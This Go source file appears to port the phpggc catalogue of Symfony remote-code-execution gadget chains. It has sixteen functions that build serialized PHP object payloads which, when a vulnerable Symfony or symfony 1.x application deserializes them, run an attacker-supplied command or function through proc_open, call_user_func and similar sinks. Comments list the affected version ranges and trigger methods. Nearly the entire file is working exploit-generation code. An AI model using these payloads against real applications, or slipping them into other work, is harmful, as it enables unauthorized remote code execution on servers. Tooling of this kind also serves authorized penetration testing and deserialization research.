package php

import "time"

// This file ports the gadget chains in phpggc/gadgetchains/Symfony/RCE.
// Each function returns bytes byte-identical to phpggc's CLI output for
// the same chain id and parameters. Affected version ranges and gadget
// vectors are documented per-chain; see README.md for the catalog.

// SymfonyRCE1 builds the Symfony v3.1.0-v3.4.34 Command chain by cfreal:
// ApcuAdapter -> AbstractAdapter::__destruct fires mergeByLifetime
// (set to proc_open) on the deferred set (the command). Vector:
// __destruct.
func SymfonyRCE1(command string) []byte {
	return Dump(Object(
		phpClass("Symfony.CacheApcuAdapter"),
		Priv(phpClass("Symfony.CacheAbstractAdapter"), phpFunc("mergeByLifetime"), Str(phpFunc("proc_open"))),
		Priv(phpClass("Symfony.CacheAbstractAdapter"), phpProp("namespace"), ArrayOf()),
		Priv(phpClass("Symfony.CacheAbstractAdapter"), phpProp("deferred"), Str(command)),
	))
}

// symfonyPhpEngineTemplate builds the shared inner gadget used by RCE/2
// / RCE/3: a Templating PhpEngine whose StringStorage cache holds the
// PHP code to eval at render time.
func symfonyPhpEngineTemplate(wrappedCode string) Node {
	return Object(
		phpClass("Symfony.FinderExpression"),
		Priv(phpClass("Symfony.FinderExpression"), phpProp("value"), Object(
			phpClass("Symfony.TemplatingPhpEngine"),
			Prot(phpProp("parser"), Object(phpClass("Symfony.TemplatingTemplateNameParser"))),
			Prot(phpProp("cache"), ArrayOf(Entry(Str(phpLiteral("empty")), Object(
				phpClass("Symfony.TemplatingStringStorage"),
				Prot(phpProp("template"), Str(wrappedCode)),
			)))),
			Prot(phpFunc("current"), Object(phpClass("Symfony.TemplatingTemplateReference"))),
			Prot(phpProp("globals"), ArrayOf()),
		)),
	)
}

// SymfonyRCE2 builds the Symfony 2.3.42-2.6 PHPCode chain by cfreal:
// ProcessPipes -> Expression -> PhpEngine. Vector: __destruct.
func SymfonyRCE2(code string) []byte {
	wrapped := renderTemplate("wrap_die", code)

	return Dump(Object(
		phpClass("Symfony.ProcessPipes"),
		Priv(phpClass("Symfony.ProcessPipes"), phpProp("files"), ArrayOf(
			Entry(Int(0), symfonyPhpEngineTemplate(wrapped)),
		)),
	))
}

// SymfonyRCE3 builds the Symfony 2.6-2.8.32 PHPCode chain by cfreal:
// WindowsPipes -> Expression -> PhpEngine. Vector: __destruct.
func SymfonyRCE3(code string) []byte {
	wrapped := renderTemplate("wrap_die", code)

	return Dump(Object(
		phpClass("Symfony.ProcessWindowsPipes"),
		Priv(phpClass("Symfony.ProcessWindowsPipes"), phpProp("files"), ArrayOf(
			Entry(Int(0), symfonyPhpEngineTemplate(wrapped)),
		)),
	))
}

// SymfonyRCE4 builds the Symfony 3.4.0-34 / 4.2.0-11 / 4.3.0-7 chain by
// Bee13oy: TagAwareAdapter -> ProxyAdapter with setInnerItem=function.
// Vector: __destruct.
func SymfonyRCE4(function, parameter string) []byte {
	cacheItem := Object(
		phpClass("Symfony.CacheItem"),
		Prot(phpProp("poolHash"), Int(1)),
		Prot(phpProp("innerItem"), Str(parameter)),
	)
	proxy := Object(
		phpClass("Symfony.CacheProxyAdapter"),
		Priv(phpClass("Symfony.CacheProxyAdapter"), phpProp("poolHash"), Int(1)),
		Priv(phpClass("Symfony.CacheProxyAdapter"), phpFunc("setInnerItem"), Str(function)),
	)

	return Dump(Object(
		phpClass("Symfony.CacheTagAwareAdapter"),
		Priv(phpClass("Symfony.CacheTagAwareAdapter"), phpProp("deferred"), ArrayOf(
			Entry(Int(0), cacheItem),
		)),
		Priv(phpClass("Symfony.CacheTagAwareAdapter"), phpProp("pool"), proxy),
	))
}

// SymfonyRCE5 builds the Symfony 5.2.* chain by Bee13oy: DumpDataCollector
// -> FormErrorIterator (nested) -> RedisProxy -> Dumper -> ProxyAdapter
// -> NullAdapter with createCacheItem=function. Vector: __destruct.
func SymfonyRCE5(function, parameter string) []byte {
	nullAdapter := Object(
		phpClass("Symfony.CacheNullAdapter"),
		Priv(phpClass("Symfony.CacheNullAdapter"), phpFunc("createCacheItem"), Str(function)),
	)
	proxyAdapter := Object(
		phpClass("Symfony.CacheProxyAdapter"),
		Priv(phpClass("Symfony.CacheProxyAdapter"), phpFunc("createCacheItem"), Str(phpFunc("dd"))),
		Priv(phpClass("Symfony.CacheProxyAdapter"), phpProp("namespace"), Str(phpLiteral("empty"))),
		Priv(phpClass("Symfony.CacheProxyAdapter"), phpProp("pool"), nullAdapter),
	)
	dumper := Object(
		phpClass("Symfony.ConsoleDumper"),
		Priv(phpClass("Symfony.ConsoleDumper"), phpProp("handler"), ArrayOf(
			Entry(Int(0), proxyAdapter),
			Entry(Int(1), Str(phpFunc("getItem"))),
		)),
	)
	redis := Object(
		phpClass("Symfony.CacheRedisProxy"),
		Priv(phpClass("Symfony.CacheRedisProxy"), phpProp("redis"), Str(parameter)),
		Priv(phpClass("Symfony.CacheRedisProxy"), phpProp("initializer"), dumper),
	)
	innerForm := Object(
		phpClass("Symfony.FormErrorIterator"),
		Pub(phpProp("form"), redis),
		Priv(phpClass("Symfony.FormErrorIterator"), phpProp("errors"), ArrayOf()),
	)
	outerForm := Object(
		phpClass("Symfony.FormErrorIterator"),
		Pub(phpProp("form"), Null()),
		Priv(phpClass("Symfony.FormErrorIterator"), phpProp("errors"), ArrayOf(
			Entry(Int(0), innerForm),
		)),
	)
	dataEntry := ArrayOf(
		Entry(Str(phpProp("data")), Str(phpLiteral("1"))),
		Entry(Str(phpProp("name")), outerForm),
		Entry(Str(phpProp("file")), Str(phpLiteral("3"))),
		Entry(Str(phpProp("line")), Str(phpLiteral("4"))),
	)

	return Dump(Object(
		phpClass("Symfony.DumpDataCollector"),
		Prot(phpProp("data"), ArrayOf(
			Entry(Int(0), dataEntry),
			Entry(Int(1), Null()),
			Entry(Int(2), Null()),
		)),
		Priv(phpClass("Symfony.DumpDataCollector"), phpProp("stopwatch"), Null()),
		Priv(phpClass("Symfony.DumpDataCollector"), phpProp("fileLinkFormat"), Null()),
		Priv(phpClass("Symfony.DumpDataCollector"), phpProp("dataCount"), Int(0)),
		Priv(phpClass("Symfony.DumpDataCollector"), phpProp("isCollected"), Bool(false)),
		Priv(phpClass("Symfony.DumpDataCollector"), phpProp("clonesCount"), Int(0)),
		Priv(phpClass("Symfony.DumpDataCollector"), phpProp("clonesIndex"), Int(0)),
	))
}

// SymfonyRCE6 builds the Symfony v3.4.0-BETA4-v3.4.49 / v4.0.0-BETA4-
// v4.1.13 Command chain by cfreal: ImportConfigurator -> RedisProxy
// -> InstanceofConfigurator -> Psr6Cache -> PhpArrayAdapter with
// createCacheItem=proc_open and values[command]=[]. Vector: __destruct.
func SymfonyRCE6(command string) []byte {
	phpArray := Object(
		phpClass("Symfony.CachePhpArrayAdapter"),
		Priv(phpClass("Symfony.CachePhpArrayAdapter"), phpProp("values"), ArrayOf(
			Entry(Str(command), ArrayOf()),
		)),
		Priv(phpClass("Symfony.CachePhpArrayAdapter"), phpFunc("createCacheItem"), Str(phpFunc("proc_open"))),
	)
	psr6 := Object(
		phpClass("Symfony.CachePsr6Cache"),
		Priv(phpClass("Symfony.CachePsr6Cache"), phpProp("pool"), phpArray),
	)
	instanceOf := Object(
		phpClass("Symfony.DIInstanceofConfigurator"),
		Prot(phpProp("parent"), psr6),
	)
	redis := Object(
		phpClass("Symfony.CacheRedisProxy"),
		Priv(phpClass("Symfony.CacheRedisProxy"), phpProp("initializer"), instanceOf),
		Priv(phpClass("Symfony.CacheRedisProxy"), phpProp("redis"), Str(command)),
	)

	return Dump(Object(
		phpClass("Symfony.RoutingImportConfigurator"),
		Priv(phpClass("Symfony.RoutingImportConfigurator"), phpProp("parent"), redis),
	))
}

// SymfonyRCE7 builds the Symfony v3.2.0-v3.4.34 / v4.0.0-v4.2.11 /
// v4.3.0-v4.3.7 chain by cfreal: TagAwareAdapter with deferred=parameter
// and getTagsByKey=function. Vector: __destruct.
func SymfonyRCE7(function, parameter string) []byte {
	return Dump(Object(
		phpClass("Symfony.CacheTagAwareAdapter"),
		Priv(phpClass("Symfony.CacheTagAwareAdapter"), phpProp("deferred"), Str(parameter)),
		Priv(phpClass("Symfony.CacheTagAwareAdapter"), phpFunc("getTagsByKey"), Str(function)),
	))
}

// SymfonyRCE8 builds the Symfony v3.4.0-v4.4.18 / v5.0.0-v5.2.1 chain by
// Bee13oy: AliasConfigurator -> RewindableGenerator -> Router whose
// matcher_class is a CustomFilterIterator with context=[function] and
// collection=ArrayIterator carrying [parameter]. Vector: __destruct.
func SymfonyRCE8(function, parameter string) []byte {
	router := Object(
		phpClass("Symfony.RoutingRouter"),
		Prot(phpProp("matcher"), Null()),
		Prot(phpProp("context"), ArrayOf(Entry(Int(0), Str(function)))),
		Prot(phpProp("collection"), Object(
			phpClass("ArrayIterator"),
			IndexedProp(0, Int(0)),
			IndexedProp(1, ArrayOf(Entry(Int(0), Str(parameter)))),
			IndexedProp(2, ArrayOf()),
			IndexedProp(3, Null()),
		)),
		Prot(phpProp("options"), ArrayOf(
			Entry(Str(phpProp("matcher_class")), Str(phpClass("Symfony.FinderCustomFilterIterator"))),
			Entry(Str(phpProp("cache_dir")), Null()),
		)),
	)
	gen := Object(
		phpClass("Symfony.DIRewindableGenerator"),
		Priv(phpClass("Symfony.DIRewindableGenerator"), phpProp("generator"), ArrayOf(
			Entry(Int(0), router),
			Entry(Int(1), Str(phpFunc("getMatcher"))),
		)),
	)

	return Dump(Object(
		phpClass("Symfony.DIAliasConfigurator"),
		Priv(phpClass("Symfony.DIAbstractServiceConfigurator"), phpProp("defaultTags"), gen),
	))
}

// SymfonyRCE9 builds the Symfony 2.6.0-4.4.18 chain by ambionics:
// WindowsPipes -> SortableIterator -> ArrayObject -> call_user_func
// fires function(parameter). Vector: __destruct.
func SymfonyRCE9(function, parameter string) []byte {
	arrObj := Object(
		phpClass("ArrayObject"),
		IndexedProp(0, Int(0)),
		IndexedProp(1, ArrayOf(
			Entry(Int(0), Str(function)),
			Entry(Int(1), Str(parameter)),
		)),
		IndexedProp(2, ArrayOf()),
		IndexedProp(3, Null()),
	)
	sortable := Object(
		phpClass("Symfony.FinderSortableIterator"),
		Priv(phpClass("Symfony.FinderSortableIterator"), phpProp("iterator"), arrObj),
		Priv(phpClass("Symfony.FinderSortableIterator"), phpProp("sort"), Str(phpFunc("call_user_func"))),
	)

	return Dump(Object(
		phpClass("Symfony.ProcessWindowsPipes"),
		Priv(phpClass("Symfony.ProcessWindowsPipes"), phpProp("fileHandles"), sortable),
	))
}

// SymfonyRCE10 builds the Symfony 2.0.4-5.4.24 chain by ambionics:
// BrowserKit Response -> SortableIterator -> ArrayObject. Vector:
// __toString (Response is castable to string in the BrowserKit dump).
func SymfonyRCE10(function, parameter string) []byte {
	arrObj := Object(
		phpClass("ArrayObject"),
		IndexedProp(0, Int(0)),
		IndexedProp(1, ArrayOf(
			Entry(Int(0), Str(function)),
			Entry(Int(1), Str(parameter)),
		)),
		IndexedProp(2, ArrayOf()),
		IndexedProp(3, Null()),
	)
	sortable := Object(
		phpClass("Symfony.FinderSortableIterator"),
		Priv(phpClass("Symfony.FinderSortableIterator"), phpProp("iterator"), arrObj),
		Priv(phpClass("Symfony.FinderSortableIterator"), phpProp("sort"), Str(phpFunc("call_user_func"))),
	)

	return Dump(Object(
		phpClass("Symfony.BrowserKitResponse"),
		Priv(phpClass("Symfony.BrowserKitResponse"), phpProp("headers"), sortable),
	))
}

// SymfonyRCE11 builds the Symfony 2.0.4-5.4.24 chain by ambionics:
// AnonymousToken (Custom serialize) -> ConstraintViolationList ->
// SortableIterator -> nested ConstraintViolationList -> array[function,
// parameter]. Vector: __destruct via Custom serialize wrapper.
func SymfonyRCE11(function, parameter string) []byte {
	innerList := Object(
		phpClass("Symfony.ValidatorConstraintViolationList"),
		Priv(phpClass("Symfony.ValidatorConstraintViolationList"), phpProp("violations"), ArrayOf(
			Entry(Int(0), Str(function)),
			Entry(Int(1), Str(parameter)),
		)),
	)
	sortable := Object(
		phpClass("Symfony.FinderSortableIterator"),
		Priv(phpClass("Symfony.FinderSortableIterator"), phpProp("iterator"), innerList),
		Priv(phpClass("Symfony.FinderSortableIterator"), phpProp("sort"), Str(phpFunc("call_user_func"))),
	)
	outerList := Object(
		phpClass("Symfony.ValidatorConstraintViolationList"),
		Priv(phpClass("Symfony.ValidatorConstraintViolationList"), phpProp("violations"), sortable),
	)
	body := ArrayOf(
		Entry(Int(0), Null()),
		Entry(Int(1), outerList),
	)

	return Dump(Custom(phpClass("Symfony.SecurityAnonymousToken"), body))
}

// symfonyOutputEscaperArrayDecorator is the legacy Symfony 1.x decorator
// used by RCE/12 / RCE/13 / RCE/15 / RCE/16: __toString fires the
// escapingMethod (e.g. system) on the wrapped value.
func symfonyOutputEscaperArrayDecorator(function, parameter string) Node {
	return Object(
		phpClass("Symfony.sfOutputEscaperArrayDecorator"),
		Prot(phpProp("value"), ArrayOf(Entry(Int(0), Str(parameter)))),
		Prot(phpProp("escapingMethod"), Str(function)),
	)
}

// SymfonyRCE12 builds the symfony 1.3.0-1.5.13~17 chain by ambionics:
// Swift_KeyCache_DiskKeyCache -> sfOutputEscaperArrayDecorator with
// _keys = decorator that resolves to function(parameter). Note: phpggc
// emits the indexed value at i:1 (not i:0) for this chain. Vector:
// __destruct.
func SymfonyRCE12(function, parameter string) []byte {
	decorator := Object(
		phpClass("Symfony.sfOutputEscaperArrayDecorator"),
		Prot(phpProp("value"), ArrayOf(Entry(Int(1), Str(parameter)))),
		Prot(phpProp("escapingMethod"), Str(function)),
	)

	return Dump(Object(
		phpClass("Swift.DiskKeyCache"),
		Priv(phpClass("Swift.DiskKeyCache"), phpProp("_path"), Str(phpLiteral("thispathshouldneverexists"))),
		Priv(phpClass("Swift.DiskKeyCache"), phpProp("_keys"), decorator),
	))
}

// SymfonyRCE13 builds the symfony 1.2.0-1.2.12 chain by ambionics:
// sfDoctrinePager (Custom serialize) -> sfOutputEscaperArrayDecorator.
// Vector: Serializable.
func SymfonyRCE13(function, parameter string) []byte {
	body := symfonyOutputEscaperArrayDecorator(function, parameter)

	return Dump(Custom(phpClass("Symfony.sfDoctrinePager"), body))
}

// SymfonyRCE14 builds the symfony 1.2.0-1.2.12 chain by ambionics:
// PropelDateTime with tzString = sfOutputEscaperObjectDecorator wrapping
// sfCultureInfo. Vector: __wakeup. when fixes the datetime; tests pin
// a frozen timestamp for byte-equality against testdata.
func SymfonyRCE14(function, parameter string, when time.Time) []byte {
	dateStr := when.UTC().Format("2006-01-02 15:04:05.000000")
	culture := Object(
		phpClass("Symfony.sfCultureInfo"),
		Prot(phpProp("dataFileExt"), Str(phpLiteral(".dat"))),
		Prot(phpProp("data"), ArrayOf()),
		Prot(phpProp("culture"), Str(parameter)),
		Prot(phpProp("dataDir"), Null()),
		Prot(phpProp("dataFiles"), ArrayOf()),
		Prot(phpProp("dateTimeFormat"), Null()),
		Prot(phpProp("numberFormat"), Null()),
		Prot(phpProp("properties"), ArrayOf()),
	)
	decorator := Object(
		phpClass("Symfony.sfOutputEscaperObjectDecorator"),
		Prot(phpProp("value"), culture),
		Prot(phpProp("escapingMethod"), Str(function)),
	)

	return Dump(Object(
		phpClass("Propel.DateTime"),
		Pub(phpProp("date"), Str(dateStr)),
		Pub(phpProp("timezone_type"), Int(3)),
		Pub(phpProp("timezone"), Str(phpLiteral("UTC"))),
		Priv(phpClass("Propel.DateTime"), phpProp("dateString"), Null()),
		Priv(phpClass("Propel.DateTime"), phpProp("tzString"), decorator),
	))
}

// SymfonyRCE15 builds the symfony 1.0.0-1.1.9 chain by ambionics:
// MySQLiTableInfo with columns = sfOutputEscaperArrayDecorator. Vector:
// __wakeup.
func SymfonyRCE15(function, parameter string) []byte {
	return Dump(Object(
		phpClass("Symfony.MySQLiTableInfo"),
		Prot(phpProp("name"), Null()),
		Prot(phpProp("columns"), symfonyOutputEscaperArrayDecorator(function, parameter)),
		Prot(phpProp("foreignKeys"), ArrayOf()),
		Prot(phpProp("indexes"), ArrayOf()),
		Prot(phpProp("primaryKey"), Null()),
		Prot(phpProp("pkLoaded"), Bool(false)),
		Prot(phpProp("fksLoaded"), Bool(false)),
		Prot(phpProp("indexesLoaded"), Bool(false)),
		Prot(phpProp("colsLoaded"), Bool(false)),
		Prot(phpProp("vendorLoaded"), Bool(false)),
		Prot(phpProp("vendorSpecificInfo"), ArrayOf()),
		Prot(phpProp("conn"), Null()),
		Prot(phpProp("database"), Null()),
		Prot(phpProp("dblink"), Null()),
		Prot(phpProp("dbname"), Null()),
	))
}

// SymfonyRCE16 builds the symfony 1.1.0-1.5.18 chain by ambionics:
// sfNamespacedParameterHolder (Custom serialize) ->
// sfOutputEscaperArrayDecorator. Vector: Serializable.
func SymfonyRCE16(function, parameter string) []byte {
	body := symfonyOutputEscaperArrayDecorator(function, parameter)

	return Dump(Custom(phpClass("Symfony.sfNamespacedParameterHolder"), body))
}
